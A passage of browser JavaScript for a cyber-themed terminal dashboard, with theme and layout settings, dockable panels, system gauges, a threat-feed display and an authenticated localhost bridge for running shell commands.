      'update', 'fs-update', 'upgrade', 'settings', 'config', 'theme', 'fontsize', 'programs', 'apps',
      'python', 'python3', 'py', 'pip', 'pip3', 'node', 'npm', 'npx', 'git', 'gh', 'winget',
      'agent', 'auth', 'neofetch', 'sysmon', 'status', 'audit', 'scan', 'uname', 'whoami', 'id',
      'pwd', 'ls', 'dir', 'files', 'cd', 'cat', 'ps', 'top', 'dmesg', 'ifconfig', 'ip', 'netstat', 'ping',
      'powershell', 'pwsh', 'cmd', 'run', 'open', 'launch', 'start', 'date', 'uptime', 'free', 'df', 'env',
      'history', 'echo', 'sha256', 'base64', 'b64enc', 'b64dec', 'b32dec', 'b58dec', 'hex2txt', 'xor', 'vigenere-dec', 'aes-enc', 'aes-dec', 'hmac',
      'satellites', 'threats', 'world', 'incidents', 'archive', 'stats',
      'defense', 'projects', 'templates', 'graphics', 'mobile', 'softwares', 'store', 'biodata', 'device',
      'goto', 'deck', 'clear', 'logout', 'exit'
    ];

    const DECK_TAB_DEFS = [
      ['sysmon', '◈ SYSMON'],
      ['shell', '⚡ POWERSHELL'],
      ['vdisplay', '📺 V-DISPLAY'],
      ['wof', '🏆 TOP USERS'],
      ['files', '📁 DIRECTORY'],
      ['programs', '🚀 PROGRAMS'],
      ['network', '🌐 NET / IP'],
      ['satellites', '🛰 SATELLITES'],
      ['threats', '⚔ THREATS'],
      ['scan', '🔍 SCAN / AUDIT'],
      ['settings', '⚙ SETTINGS']
    ];

    function applyDeckPrefsToDom() {
      if (!overlay) return;
      const t = DECK_THEMES[deckPrefs.theme] || DECK_THEMES['cyber-cyan'];
      const fontObj = DECK_FONTS[deckPrefs.fontFamily] || DECK_FONTS.jetbrains;
      const accentHex = deckPrefs.accentColor || t.accent;
      const fgHex = deckPrefs.fontColor || t.fg;
      const lineH = deckPrefs.density === 'compact' ? '1.34' : deckPrefs.density === 'relaxed' ? '1.72' : '1.5';

      overlay.style.setProperty('--deck-accent', accentHex);
      overlay.style.setProperty('--deck-accent-rgb', hexToRgbTriplet(accentHex));
      overlay.style.setProperty('--deck-fg', fgHex);
      overlay.style.setProperty('--deck-fg-dim', t.dim);
      overlay.style.setProperty('--deck-bg', t.bg);
      overlay.style.setProperty('--deck-surface', t.surface);
      overlay.style.setProperty('--deck-font-family', fontObj.css);
      overlay.style.setProperty('--deck-font-size', `${deckPrefs.fontSize}px`);
      overlay.style.setProperty('--deck-line-height', lineH);
      overlay.style.setProperty('--deck-opacity', String((deckPrefs.opacity / 100).toFixed(2)));
      overlay.setAttribute('data-deck-theme', deckPrefs.theme);
      overlay.setAttribute('data-deck-cursor', deckPrefs.cursorStyle);
      overlay.setAttribute('data-deck-crt', deckPrefs.crtOverlay ? '1' : '0');
      overlay.classList.toggle('is-rail-hidden', !deckPrefs.showLeftRail);
      overlay.classList.toggle('is-bottom-hidden', !deckPrefs.showBottomDock);
      applyDeckLayoutToDom();

      if (deckPrefs.ecoMode && deckAnimId) {
        global.cancelAnimationFrame(deckAnimId);
        deckAnimId = 0;
      } else if (!deckPrefs.ecoMode && companionVisible && overlay.classList.contains('is-open') && !deckAnimId) {
        startDeckCanvasLoop();
      }
    }

    function applyDeckLayoutToDom() {
      if (!stageWrap) return;
      const panelMap = { rail: leftRailEl, center: companionWin, main: mainWin, bottom: bottomDockEl };
      const defaultsPos = {
        rail: { left: 22, top: 96 },
        center: { left: 160, top: 108 },
        main: { left: Math.max(40, global.innerWidth - 495), top: 108 },
        bottom: { left: Math.max(24, Math.round((global.innerWidth - Math.min(960, global.innerWidth * 0.84)) / 2)), top: Math.max(120, global.innerHeight - 190) }
      };

      Object.entries(panelMap).forEach(([key, el]) => {
        if (!el) return;
        const isUndocked = Boolean(companionVisible && deckLayout.undocked[key]);
        el.classList.toggle('is-undocked-panel', isUndocked);
        if (isUndocked) {
          const saved = deckLayout.pos[key] || defaultsPos[key];
          const maxLeft = Math.max(12, global.innerWidth - 260);
          const maxTop = Math.max(58, global.innerHeight - 130);
          el.style.left = `${Math.max(8, Math.min(maxLeft, saved.left ?? defaultsPos[key].left))}px`;
          el.style.top = `${Math.max(54, Math.min(maxTop, saved.top ?? defaultsPos[key].top))}px`;
          if (saved.width) el.style.width = `${Math.min(global.innerWidth - 24, Math.max(240, saved.width))}px`;
          if (saved.height) el.style.height = `${Math.min(global.innerHeight - 76, Math.max(150, saved.height))}px`;
        } else {
          el.style.left = '';
          el.style.top = '';
          el.style.width = '';
          el.style.height = '';
          el.style.zIndex = '';
        }
        const btn = panelUndockBtns[key];
        if (btn) {
          btn.textContent = isUndocked ? '⬋ DOCK' : '⬈';
          btn.title = isUndocked ? 'Re-Dock Panel into Cyberdeck Grid Layout' : 'Undock Panel to Drag & Arrange Anywhere on Screen';
          btn.classList.toggle('is-active', isUndocked);
        }
      });

      const isKbdDocked = Boolean(companionVisible && kbdVisible && deckLayout.kbdDocked);
      if (floatingKbdEl) {
        floatingKbdEl.classList.toggle('is-docked', isKbdDocked);
        if (isKbdDocked) {
          floatingKbdEl.style.left = '';
          floatingKbdEl.style.top = '';
          floatingKbdEl.style.bottom = '';
          floatingKbdEl.style.transform = '';
          floatingKbdEl.style.width = '';
          floatingKbdEl.style.height = '';
          floatingKbdEl.style.zIndex = '';
        } else if (deckLayout.pos.kbd) {
          const kp = deckLayout.pos.kbd;
          floatingKbdEl.style.left = `${Math.max(8, Math.min(global.innerWidth - 240, kp.left))}px`;
          floatingKbdEl.style.top = `${Math.max(56, Math.min(global.innerHeight - 120, kp.top))}px`;
          floatingKbdEl.style.bottom = 'auto';
          floatingKbdEl.style.transform = 'none';
          if (kp.width) floatingKbdEl.style.width = `${Math.min(global.innerWidth - 16, Math.max(520, kp.width))}px`;
          if (kp.height) floatingKbdEl.style.height = `${Math.min(global.innerHeight - 68, Math.max(228, kp.height))}px`;
        }
        floatingKbdEl.setAttribute('data-kbd-rgb', deckPrefs.kbdRgbMode);
        floatingKbdEl.setAttribute('data-kbd-style', deckPrefs.kbdRgbStyle);
        floatingKbdEl.style.setProperty('--kbd-strip-opacity', String((deckPrefs.kbdRgbBrightness / 100).toFixed(2)));
      }
      if (kbdDockBtn) {
        kbdDockBtn.textContent = deckLayout.kbdDocked ? '⬈ UNDOCK' : '⬋ DOCK';
        kbdDockBtn.classList.toggle('is-active', deckLayout.kbdDocked);
        kbdDockBtn.title = deckLayout.kbdDocked
          ? 'Detach Keyboard into Free-Floating Draggable & Resizable Window'
          : 'Auto-Fit Dock Keyboard at Bottom of Cyberdeck HUD Grid';
      }

      if (!companionVisible) {
        stageWrap.style.gridTemplateColumns = '';
        stageWrap.style.gridTemplateRows = '';
        stageWrap.style.gridTemplateAreas = '';
        return;
      }

      // Compute seamless auto-expanding docked columns (supports Bottom Dock snapped to Top, Bottom, Left Column, or Right Column!)
      const narrow = global.innerWidth <= 1180;
      const showDockedBottom = deckPrefs.showBottomDock && !deckLayout.undocked.bottom;
      const dockSide = showDockedBottom && (deckLayout.bottomDockPos === 'left' || deckLayout.bottomDockPos === 'right')
        ? deckLayout.bottomDockPos
        : null;
      if (bottomDockEl) bottomDockEl.classList.toggle('is-vertical-dock', Boolean(dockSide));

      const dockedCols = deckLayout.colOrder.filter((col) => {
        if (col === 'rail') return deckPrefs.showLeftRail && !deckLayout.undocked.rail && !narrow;
        if (col === 'center') return !deckLayout.undocked.center;
        if (col === 'main') return !deckLayout.undocked.main;
        return false;
      });
      if (dockSide === 'left') dockedCols.unshift('bottom');
      else if (dockSide === 'right') dockedCols.push('bottom');

      const colSpecs = dockedCols.length === 0
        ? ['1fr']
        : dockedCols.length === 1
        ? ['minmax(0, 1fr)']
        : dockedCols.map((col) => {
            if (col === 'center') return 'minmax(0, 1fr)';
            if (col === 'rail') return '266px';
            if (col === 'bottom') return '296px';
            if (col === 'main') return dockedCols.includes('center') ? (narrow ? '370px' : '432px') : 'minmax(0, 1fr)';
            return 'minmax(0, 1fr)';
          });

      const colCount = Math.max(1, dockedCols.length);
      const repeatArea = (name) => `"${Array(colCount).fill(name).join(' ')}"`;
      const mainRowArea = dockedCols.length ? `"${dockedCols.join(' ')}"` : '"."';

      const rows = ['auto'];
      const areas = [repeatArea('topbar')];
      if (showDockedBottom && deckLayout.bottomDockPos === 'top') {
        rows.push('auto');
        areas.push(repeatArea('bottom'));
      }
      rows.push('minmax(0, 1fr)');
      areas.push(mainRowArea);
      if (isKbdDocked) {
        rows.push('auto');
        areas.push(repeatArea('kbd'));
      }
      if (showDockedBottom && (!deckLayout.bottomDockPos || deckLayout.bottomDockPos === 'bottom')) {
        rows.push('auto');
        areas.push(repeatArea('bottom'));
      }

      stageWrap.style.gridTemplateColumns = colSpecs.join(' ');
      stageWrap.style.gridTemplateRows = rows.join(' ');
      stageWrap.style.gridTemplateAreas = areas.join(' ');
    }

    function togglePanelUndock(panelKey) {
      if (!Object.prototype.hasOwnProperty.call(deckLayout.undocked, panelKey)) return;
      deckLayout.undocked[panelKey] = !deckLayout.undocked[panelKey];
      saveDeckLayout();
      applyDeckLayoutToDom();
      const targetEl = panelKey === 'rail' ? leftRailEl : panelKey === 'center' ? companionWin : panelKey === 'main' ? mainWin : bottomDockEl;
      if (deckLayout.undocked[panelKey] && targetEl) bringPanelToFront(targetEl);
      playDeckSfx(deckLayout.undocked[panelKey] ? 'open' : 'tty-exec');
    }

    function swapDockedColumn(panelKey, dir) {
      const idx = deckLayout.colOrder.indexOf(panelKey);
      if (idx === -1) return;
      const next = idx + dir;
      if (next < 0 || next >= deckLayout.colOrder.length) return;
      const tmp = deckLayout.colOrder[next];
      deckLayout.colOrder[next] = deckLayout.colOrder[idx];
      deckLayout.colOrder[idx] = tmp;
      if (deckLayout.undocked[panelKey]) deckLayout.undocked[panelKey] = false;
      saveDeckLayout();
      applyDeckLayoutToDom();
      playDeckSfx('tty-key');
    }

    function toggleKeyboardDock() {
      deckLayout.kbdDocked = !deckLayout.kbdDocked;
      if (!kbdVisible) kbdVisible = true;
      floatingKbdEl.classList.remove('is-hidden');
      topKbdBtn.classList.add('is-active');
      saveDeckLayout();
      applyDeckLayoutToDom();
      if (!deckLayout.kbdDocked) bringPanelToFront(floatingKbdEl);
      renderFloatingKeyboardRows();
      syncKbdTargetLabel();
      playDeckSfx('tty-exec');
    }

    function resetDeckLayout() {
      deckLayout = {
        colOrder: [...DEFAULT_DECK_LAYOUT.colOrder],
        undocked: { ...DEFAULT_DECK_LAYOUT.undocked },
        kbdDocked: false,
        kbdDockPos: 'bottom',
        bottomDockPos: 'bottom',
        pos: {}
      };
      deckPrefs.showLeftRail = true;
      deckPrefs.showBottomDock = true;
      saveDeckPrefs();
      saveDeckLayout();
      applyDeckPrefsToDom();
      playDeckSfx('tty-auth-ok');
      printLine('[LAYOUT] All Cyberdeck HUD panel drawers & RGB keyboard reset and neatly docked.', 'ok');
    }

    function printLine(text, kind) {
      const line = SEC.el('div', {
        className: `cmd-line cmd-line--${kind || 'sys'}`,
        text
      });
      outputEl.appendChild(line);
      // Cap terminal log DOM nodes at 220 for lightning-fast zero-lag performance forever
      while (outputEl.children.length > 220) {
        outputEl.removeChild(outputEl.firstChild);
      }
      if (deckPrefs.autoScroll) {
        outputEl.scrollTop = outputEl.scrollHeight;
      }
      return line;
    }

    function streamLines(entries, stepMs, doneCb) {
      const delay = deckPrefs.ecoMode ? Math.min(18, stepMs) : stepMs;
      entries.forEach((item, idx) => {
        setTimeout(() => {
          printLine(item[0], item[1]);
          if (idx === entries.length - 1 && typeof doneCb === 'function') doneCb();
        }, idx * delay);
      });
    }

    function renderBottomDockCards() {
      // 1. Live Threat Stream
      bottomThreatsBody.textContent = '';
      const atks = Array.isArray(cachedThreatFeed?.liveAttacks) ? cachedThreatFeed.liveAttacks : [];
      if (atks.length) {
        const frag = document.createDocumentFragment();
        atks.slice(0, 4).forEach((a) => {
          frag.appendChild(
            SEC.el('div', { className: 'cmd-bottom-line cmd-bottom-line--warn' }, [
              SEC.el('span', { text: `[${String(a.attackType || 'ATK').toUpperCase()}] ${a.srcIp} (${a.srcCode || 'XX'}) -> ${a.dstName}` }),
              SEC.el('span', { text: a.mitreId || 'LIVE' })
            ])
          );
        });
        bottomThreatsBody.appendChild(frag);
      } else {
        bottomThreatsBody.appendChild(SEC.el('div', { className: 'cmd-bottom-line', text: 'Live global SANS / Feodo / PhishStats / Ransomware feeds syncing...' }));
      }

      // 2. Host Shell & Program Launch Stream
      bottomExecBody.textContent = '';
      if (shellExecLog.length) {
        const frag = document.createDocumentFragment();
        shellExecLog.slice(0, 4).forEach((e) => {
          frag.appendChild(
            SEC.el('div', { className: `cmd-bottom-line ${e.exitCode === 0 ? 'cmd-bottom-line--ok' : 'cmd-bottom-line--warn'}` }, [
              SEC.el('span', { text: `[${e.shell.toUpperCase()}] ${e.command}` }),
              SEC.el('span', { text: `EXIT ${e.exitCode} • ${e.durationMs}ms` })
            ])
          );
        });
        bottomExecBody.appendChild(frag);
      } else {
        bottomExecBody.appendChild(SEC.el('div', { className: 'cmd-bottom-line', text: hostAuthState.authenticated ? 'Host Bridge LIVE — run "powershell", "cmd", or "open <app>"' : 'Zero-Trust Host Bridge ready — click AUTH HOST on localhost.' }));
      }

      // 3. Kernel & Update Status
      bottomKernelBody.textContent = '';
      const syncedTxt = deckManifest.syncedAt ? deckManifest.syncedAt.slice(11, 19) + ' UTC' : 'READY';
      bottomKernelBody.appendChild(
        SEC.el('div', { className: 'cmd-bottom-line cmd-bottom-line--ok' }, [
          SEC.el('span', { text: `BUILD v${deckManifest.version || '9.3.0'} • ${deckPrefs.theme.toUpperCase()}` }),
          SEC.el('span', { text: `SYNC ${syncedTxt}` })
        ])
      );
      bottomKernelBody.appendChild(
        SEC.el('div', { className: 'cmd-bottom-line' }, [
          SEC.el('span', { text: `WORLD GATE: ${isTerminalAuthorized() ? 'ADMIN UNLOCKED' : 'LOCKED'}` }),
          SEC.el('span', { text: deckPrefs.ecoMode ? 'ECO FAST' : 'FX LIVE' })
        ])
      );
      bottomKernelBody.appendChild(
        SEC.el('div', { className: 'cmd-bottom-line' }, [
          SEC.el('span', { text: `PS STATE: ${hostAuthState.pwshState ? `PS ${hostAuthState.pwshState.psVersion}` : 'STANDBY'}` }),
          SEC.el('span', { text: `FONT ${deckPrefs.fontSize}px` })
        ])
      );
    }

    function setCompanionOpen(show, targetTab) {
      if (show && adminArenaMode) {
        adminArenaMode = false;
        topArenaBtn.textContent = '⚔ 200-QUEST ARENA';
        topArenaBtn.classList.remove('is-active');
      }
      companionVisible = Boolean(show) && terminalUnlocked && !adminArenaMode;
      overlay.classList.toggle('is-fullscreen-deck', companionVisible);
      overlay.classList.toggle('has-companion', companionVisible);
      topBarEl.classList.toggle('is-hidden', !companionVisible && !adminArenaMode);
      leftRailEl.classList.toggle('is-hidden', !companionVisible);
      companionWin.classList.toggle('is-hidden', !companionVisible);
      bottomDockEl.classList.toggle('is-hidden', !companionVisible);
      deckToggleBtn.classList.toggle('is-active', companionVisible);
      if (targetTab) activeDeckTab = targetTab;
      if (companionVisible) {
        applyDeckPrefsToDom();
        renderDeckTabs();
        renderCompanionBody();
        renderBottomDockCards();
        startDeckCanvasLoop();
        if (typeof stopCtfMultiHud === 'function') stopCtfMultiHud();
      } else {
        stopDeckCanvasLoop();
      }
    }

    function toggleAdminArenaMode(force) {
      if (!terminalUnlocked) return;
      const next = typeof force === 'boolean' ? force : !adminArenaMode;
      adminArenaMode = next;
      topArenaBtn.textContent = adminArenaMode ? '← ADMIN CYBERDECK' : '⚔ 200-QUEST ARENA';
      topArenaBtn.classList.toggle('is-active', adminArenaMode);
      if (adminArenaMode) {
        companionVisible = false;
        overlay.classList.remove('is-fullscreen-deck', 'has-companion');
        stageWrap.style.gridTemplateColumns = '';
        stageWrap.style.gridTemplateRows = '';
        stageWrap.style.gridTemplateAreas = '';
        topBarEl.classList.remove('is-hidden');
        leftRailEl.classList.add('is-hidden');
        companionWin.classList.add('is-hidden');
        bottomDockEl.classList.add('is-hidden');
        stopDeckCanvasLoop();
        if (typeof startCtfMultiHud === 'function') startCtfMultiHud();
        playHudSfx('open');
        printLine('[ADMIN ARENA MODE] Switched to 200-Quest Real-Time Cybersecurity Training Arena + Crypto/Codec Lab (Admin Clearance Retained! Click "← ADMIN CYBERDECK" or type "arena" to switch back anytime).', 'ok');
      } else {
        if (typeof stopCtfMultiHud === 'function') stopCtfMultiHud();
        setCompanionOpen(true, activeDeckTab || 'shell');
        playHudSfx('tty-exec');
        printLine('[ADMIN CYBERDECK] Returned to Full-Screen Admin Cyberdeck.', 'ok');
      }
    }

    async function fetchAdminWofForDeck() {
      const apiBase = typeof resolveCtfLeaderboardOrigin === 'function' ? resolveCtfLeaderboardOrigin() : { ok: isLocalHostOrigin(), base: '' };
      let data = null;
      if (isLocalHostOrigin() && hostAuthState.authenticated) {
        data = await fetch('/api/admin/ctf-wall-of-fame', { credentials: 'include', cache: 'no-store' })
          .then((r) => (r.ok ? r.json() : null))
          .catch(() => null);
      }
      if (!data || !Array.isArray(data.entries)) {
        if (apiBase && apiBase.ok) {
          data = await fetch(`${apiBase.base}/api/public/ctf-leaderboard`, { cache: 'no-store' })
            .then((r) => (r.ok ? r.json() : null))
            .catch(() => null);
        }
      }
      if (!data || !Array.isArray(data.entries)) {
        data = await fetch('assets/data/wall-of-fame.json', { cache: 'no-store' })
          .then((r) => (r.ok ? r.json() : null))
          .catch(() => null);
      }
      cachedAdminWofData = data || { entries: [], wallOfFame: [] };
      if (activeDeckTab === 'wof') renderCompanionBody();
    }

    function renderDeckTabs() {
      deckTabsBar.textContent = '';
      const frag = document.createDocumentFragment();
      DECK_TAB_DEFS.forEach(([id, lbl]) => {
        frag.appendChild(
          SEC.el('button', {
            type: 'button',
            role: 'tab',
            'aria-selected': String(activeDeckTab === id),
            className: `cmd-deck-tab${activeDeckTab === id ? ' is-active' : ''}`,
            text: lbl,
            onClick: () => {
              activeDeckTab = id;
              renderDeckTabs();
              renderCompanionBody();
              if (id === 'files' && hostAuthState.authenticated && !hostAuthState.fsData) fetchHostDirectory('');
              if (id === 'shell' && hostAuthState.authenticated && !hostAuthState.pwshState) fetchHostPwshState();
              if (id === 'programs' && hostAuthState.authenticated && !hostAuthState.programsData) fetchHostPrograms();
              if (id === 'satellites' && !cachedSatFeed) fetchSatellitesForDeck();
              if (id === 'threats' && !cachedThreatFeed) fetchThreatsForDeck();
              if (id === 'wof') fetchAdminWofForDeck();
            }
          })
        );
      });
      deckTabsBar.appendChild(frag);
    }

    function renderShellModeBar() {
      shellModeBar.textContent = '';
      [
        ['fs-os', 'FS-OS AGENTIC'],
        ['powershell', '⚡ POWERSHELL'],
        ['cmd', '▣ CMD HOST']
      ].forEach(([mode, lbl]) => {
        shellModeBar.appendChild(
          SEC.el('button', {
            type: 'button',
            className: `cmd-mode-pill${activeShellMode === mode ? ' is-active' : ''}`,
            text: lbl,
            onClick: () => {
              if (mode === 'powershell') enterPowerShellConsole('');
              else if (mode === 'cmd') enterCmdConsole('');
              else {
                activeShellMode = 'fs-os';
                syncTerminalLockUi();
                printLine('[SHELL MODE] Switched to FS-OS Agentic Linux/OSINT console.', 'sys');
              }
            }
          })
        );
      });
    }

    const VISITOR_QUICK_CMDS = ['quests', 'hop next', 'tools', 'rank', 'vdisplay', 'cctv', 'anon', 'browser', 'leak', 'world', 'logout'];

    function renderQuickChips() {
      chipsWrap.textContent = '';
      const role = getTerminalRole();
      const list = terminalUnlocked ? UNLOCKED_QUICK_CMDS : (role === 'user' ? VISITOR_QUICK_CMDS : LOCKED_QUICK_CMDS);
      const frag = document.createDocumentFragment();
      list.forEach((qc) => {
        frag.appendChild(
          SEC.el('button', {
            type: 'button',
            className: 'cmd-chip',
            text: qc,
            onClick: () => executeCommand(qc)
          })
        );
      });
      chipsWrap.appendChild(frag);
    }

    function syncHostBridgeBadges() {
      if (hostAuthState.authenticated) {
        const hn = hostAuthState.sysinfo?.hostname || 'LOCALHOST';
        deckHostBadge.textContent = `HOST LIVE // ${hn.toUpperCase()}`;
        deckHostBadge.className = 'cmd-auth-badge cmd-auth-badge--active';
        topAuthBtn.textContent = 'HOST READY';
        topAuthBtn.className = 'cmd-mini-btn cmd-mini-btn--ok';
        if (hostAuthState.cwd) {
          deckCwdEl.textContent = `CWD // ${hostAuthState.cwd}`;
        }
      } else {
        deckHostBadge.textContent = 'HOST BRIDGE // VAULT AUTH REQ';
        deckHostBadge.className = 'cmd-auth-badge cmd-auth-badge--locked';
        topAuthBtn.textContent = 'AUTH HOST';
        topAuthBtn.className = 'cmd-mini-btn cmd-mini-btn--amber';
        deckCwdEl.textContent = 'CWD // BROWSER SANDBOX (AUTH FOR HOST PC)';
      }

      const si = hostAuthState.sysinfo;
      const fps = global.FS_HOLO ? global.FS_HOLO.getFps() : 60;
      const fpsEl = document.getElementById('cmd-rail-fps');
      if (fpsEl) fpsEl.textContent = `${fps} FPS`;

      let cpuPct = 18;
      let ramPct = 36;
      if (si) {
        cpuPct = Math.max(1, Math.min(100, Number(si.cpuLoadPct) || 12));
        ramPct = Math.max(1, Math.min(100, Number(si.memUsedPct) || 35));
        deckCpuText.textContent = `CPU ${cpuPct}% (${si.cpuCores}C)`;
        deckCpuFill.style.width = `${Math.max(4, cpuPct)}%`;
        deckRamText.textContent = `RAM ${si.memUsedGb}/${si.memTotalGb}GB (${ramPct}%)`;
        deckRamFill.style.width = `${Math.max(4, ramPct)}%`;
      } else {
        cpuPct = Math.max(8, Math.min(68, Math.round(62 - fps * 0.65)));
        ramPct = 34;
        deckCpuText.textContent = `HUD ${fps} FPS`;
        deckCpuFill.style.width = `${cpuPct}%`;
        const threads = navigator.hardwareConcurrency || 8;
        deckRamText.textContent = `THREADS ${threads}C`;
        deckRamFill.style.width = `${ramPct}%`;
      }

      // Update left rail SVG gauges + Per-Core CPU Equalizer in-place (zero DOM recreation!)
      const circ = 201.06;
      cpuRing.fg.setAttribute('stroke-dashoffset', String((circ * (1 - cpuPct / 100)).toFixed(1)));
      ramRing.fg.setAttribute('stroke-dashoffset', String((circ * (1 - ramPct / 100)).toFixed(1)));
      railCpuVal.textContent = `${cpuPct}%`;
      railRamVal.textContent = `${ramPct}%`;

      const coreArr = Array.isArray(si?.perCorePct) && si.perCorePct.length
        ? si.perCorePct.slice(0, 16)
        : Array.from({ length: Math.min(12, navigator.hardwareConcurrency || 8) }, (_, idx) => Math.max(10, Math.min(92, Math.round(cpuPct * (0.65 + ((idx * 29) % 70) / 100)))));
      if (railCoreBarsEl.children.length !== coreArr.length) {
        railCoreBarsEl.textContent = '';
        coreArr.forEach((_, idx) => {
          railCoreBarsEl.appendChild(SEC.el('div', { className: 'cmd-core-bar', title: `Core ${idx + 1}` }));
        });
      }
      coreArr.forEach((pct, idx) => {
        const bar = railCoreBarsEl.children[idx];
        if (bar) {
          bar.style.height = `${Math.max(12, Math.min(100, pct))}%`;
          bar.title = `Core ${idx + 1}: ${pct}%`;
        }
      });

      const satsCount = cachedSatFeed ? cachedSatFeed.length : (global.FS_HOLO && global.FS_HOLO.getSatellites ? global.FS_HOLO.getSatellites().length : 0);
      const threatCount = cachedThreatFeed?.liveAttacks?.length || 0;
      railSatsVal.textContent = `${satsCount || 322} LIVE`;
      railThreatsVal.textContent = `${threatCount || 109}+ IOCs`;
      railWorldVal.textContent = isTerminalAuthorized() ? 'UNLOCKED' : 'LOCKED';
      railBuildVal.textContent = `v${deckManifest.version || '10.0.0'}`;
    }

    function syncTerminalLockUi() {
      const role = getTerminalRole();
      if (role !== 'admin') {
        promptPrefixEl.textContent = role === 'user' ? 'mirage@fs-os:~$' : 'fs-os@tty0:~$';
        promptPrefixEl.classList.remove('is-root');
        authBadgeEl.textContent = role === 'user' ? 'TTY0 // SECTOR MIRAGE' : 'TTY0 // CTF LABYRINTH';
        authBadgeEl.className = role === 'user' ? 'cmd-auth-badge cmd-auth-badge--active' : 'cmd-auth-badge cmd-auth-badge--locked';
        diodeEl.className = role === 'user' ? 'hud-diode hud-diode--cyan' : 'hud-diode hud-diode--amber';
        inputEl.placeholder = role === 'user'
          ? 'Sector Mirage active — type "quests", "tools", "vdisplay", "cctv", "anon", "browser", "world"...'
          : 'TTY0 SEALED — type "quests", "challenge", "ls", or "tools" to begin CTF elevation...';
        shellModeBar.setAttribute('hidden', '');
        deckToggleBtn.setAttribute('hidden', '');
      } else {
        const shortCwd = hostAuthState.cwd ? hostAuthState.cwd.split(/[\\/]/).slice(-2).join('\\') : 'FS-OS';
        promptPrefixEl.textContent = activeShellMode === 'powershell'
          ? `PS ${shortCwd}>`
          : activeShellMode === 'cmd'
          ? `${shortCwd}>`
          : 'root@fs-os:~#';
        promptPrefixEl.classList.add('is-root');
        authBadgeEl.textContent = hostAuthState.authenticated ? 'ROOT // HOST LIVE' : 'TTY0 // ROOT ACTIVE';
        authBadgeEl.className = 'cmd-auth-badge cmd-auth-badge--active';
        diodeEl.className = 'hud-diode hud-diode--emerald';
        inputEl.placeholder = activeShellMode === 'powershell'
          ? 'Enter real Windows PowerShell cmdlet (e.g. Get-Process, Get-ChildItem, ipconfig)...'
          : activeShellMode === 'cmd'
          ? 'Enter real Windows CMD command (e.g. dir, ipconfig, netstat -an)...'
          : 'Enter command (update, powershell, programs, settings, open chrome, files, ip)...';
        shellModeBar.removeAttribute('hidden');
        deckToggleBtn.removeAttribute('hidden');
        renderShellModeBar();
      }
      syncHostBridgeBadges();
      renderQuickChips();
      if (typeof syncCtfMultiHudVisibility === 'function') syncCtfMultiHudVisibility();
    }

    // --- Lightning-Fast 20 FPS Throttled Oscilloscope & Tactical Background Loop ---
    function drawDeckBgFrame(ts) {
      if (!companionVisible || !overlay.classList.contains('is-open') || deckPrefs.ecoMode || uiState.reducedFx) {
        deckAnimId = 0;
        return;
      }
      deckAnimId = global.requestAnimationFrame(drawDeckBgFrame);
      if (document.hidden || (ts - lastAnimDrawTs) < 50) return; // Strict 20 FPS budget for zero lag!
      lastAnimDrawTs = ts;

      const rgb = hexToRgbTriplet(deckPrefs.accentColor || DECK_THEMES[deckPrefs.theme]?.accent || '#38ecff');

      // 1. Center Stage Subtle Tactical Grid + Reticle
      const rect = companionWin.getBoundingClientRect();
      if (rect.width > 120 && rect.height > 120) {
        const w = Math.floor(rect.width);
        const h = Math.floor(rect.height);
        if (bgCanvas.width !== w || bgCanvas.height !== h) {
          bgCanvas.width = w;
          bgCanvas.height = h;
        }
        const c = bgCanvas.getContext('2d');
        c.clearRect(0, 0, w, h);
        c.strokeStyle = `rgba(${rgb}, 0.045)`;
        c.lineWidth = 1;
        const step = 34;
        const shift = (ts * 0.01) % step;
        for (let x = shift; x < w; x += step) {
          c.beginPath(); c.moveTo(x, 0); c.lineTo(x, h); c.stroke();
        }
        for (let y = 0; y < h; y += step) {
          c.beginPath(); c.moveTo(0, y); c.lineTo(w, y); c.stroke();
        }
      }

      // 2. Left Rail Dual-Trace Live Hardware Oscilloscope
      if (deckPrefs.showLeftRail && railOscCanvas.offsetWidth > 40) {
        const ow = Math.floor(railOscCanvas.offsetWidth);
        const oh = Math.floor(railOscCanvas.offsetHeight) || 54;
        if (railOscCanvas.width !== ow || railOscCanvas.height !== oh) {
          railOscCanvas.width = ow;
          railOscCanvas.height = oh;
        }
        const oc = railOscCanvas.getContext('2d');
        oc.clearRect(0, 0, ow, oh);
        oc.strokeStyle = `rgba(${rgb}, 0.14)`;
        oc.lineWidth = 1;
        oc.beginPath(); oc.moveTo(0, oh * 0.5); oc.lineTo(ow, oh * 0.5); oc.stroke();

        const drawWave = (arr, col, phase) => {
          oc.strokeStyle = col;
          oc.lineWidth = 1.4;
          oc.beginPath();
          for (let i = 0; i < arr.length; i += 1) {
            const px = (i / (arr.length - 1)) * ow;
            const py = oh - 6 - (arr[i] / 100) * (oh - 14) + Math.sin(ts * 0.004 + i * 0.32 + phase) * 2;
            if (i === 0) oc.moveTo(px, py);
            else oc.lineTo(px, py);
          }
          oc.stroke();
        };
        drawWave(cpuHistory, `rgba(${rgb}, 0.85)`, 0);
        drawWave(ramHistory, 'rgba(46, 242, 164, 0.72)', 1.7);
      }
    }

    function startDeckCanvasLoop() {
      if (!deckAnimId && !deckPrefs.ecoMode && !uiState.reducedFx) {
        deckAnimId = global.requestAnimationFrame(drawDeckBgFrame);
      }
      if (!sysPollTimer) {
        const tickClock = () => {
          const d = new Date();
          const loc = `${String(d.getHours()).padStart(2, '0')}:${String(d.getMinutes()).padStart(2, '0')}:${String(d.getSeconds()).padStart(2, '0')}`;
          deckClockEl.textContent = `${loc} LOC // ${d.toISOString().slice(11, 19)} UTC`;
          if (typeof syncVDisplayTray === 'function') syncVDisplayTray(loc, d);
        };
        tickClock();
        sysPollTimer = setInterval(() => {
          tickClock();
          if (hostAuthState.authenticated && companionVisible && overlay.classList.contains('is-open')) {
            fetchHostSysinfo(false);
          } else {
            const fps = global.FS_HOLO ? global.FS_HOLO.getFps() : 60;
            cpuHistory.push(Math.max(8, Math.min(72, 58 - fps * 0.6 + (Math.random() * 5 - 2.5))));
            if (cpuHistory.length > 48) cpuHistory.shift();
            syncHostBridgeBadges();
          }
        }, 2000);
      }
    }

    function stopDeckCanvasLoop() {
      if (deckAnimId) {
        global.cancelAnimationFrame(deckAnimId);
        deckAnimId = 0;
      }
      if (sysPollTimer) {
        clearInterval(sysPollTimer);
        sysPollTimer = null;
      }
    }

    // --- Authenticated Zero-Trust Host Bridge & Live Manifest API Calls ---
    async function fetchHostPwshState() {
      if (!hostAuthState.authenticated) return null;
      try {
        const r = await fetch('/api/admin/terminal/pwsh-state', { credentials: 'same-origin', cache: 'no-store' });
        if (!r.ok) return null;
        const data = await r.json();
        hostAuthState.pwshState = data;
        if (data.cwd) hostAuthState.cwd = data.cwd;
